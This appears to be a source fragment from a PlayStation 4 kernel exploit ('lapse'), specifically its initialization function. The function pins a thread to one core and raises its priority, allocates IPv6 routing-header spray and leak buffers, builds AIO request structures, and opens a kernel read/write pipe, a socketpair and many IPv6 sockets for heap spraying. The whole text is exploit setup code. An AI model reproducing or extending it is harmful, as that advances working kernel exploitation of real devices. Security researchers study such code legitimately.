// PS4 exploit initialization boundary (E9/T-903).
function init() {
  logger.info('Environment init started...');

  if (typeof diag !== 'undefined') {
    diag.checkpoint('INIT', 'lapse init');
  }

  pin_to_core(MAIN_CORE);
  set_rtprio(RTP);

  spray_rthdr0_addr = mem.alloc(0x100, false, 'lapse:spray_rthdr0');
  spray_rthdr0_len = build_rthdr(spray_rthdr0_addr, 0x80);
  leak_rthdr0_addr = mem.alloc(0x800, false, 'lapse:leak_rthdr0');

  const aio_rw_req_buf = mem.alloc(
    SceKernelAioRWRequest.sizeof * AIO_MAX_NUM,
    false,
    'lapse:reqs1',
  );
  reqs1 = SceKernelAioRWRequest.new(aio_rw_req_buf);

  make_karw_pipe();
  [block_ss[0], block_ss[1]] = make_socketpair(AF_UNIX, SOCK_STREAM);
  logger.debug(`block_ss: ${block_ss}`);

  for (let i = 0; i < ipv6_socks.length; i++) {
    ipv6_socks[i] = make_socket(AF_INET6, SOCK_DGRAM);
  }
  for (let i = 0; i < spray_socks.length; i++) {
    spray_socks[i] = make_socket(AF_INET6, SOCK_DGRAM);
  }

  logger.info('Environment init completed !!');
}
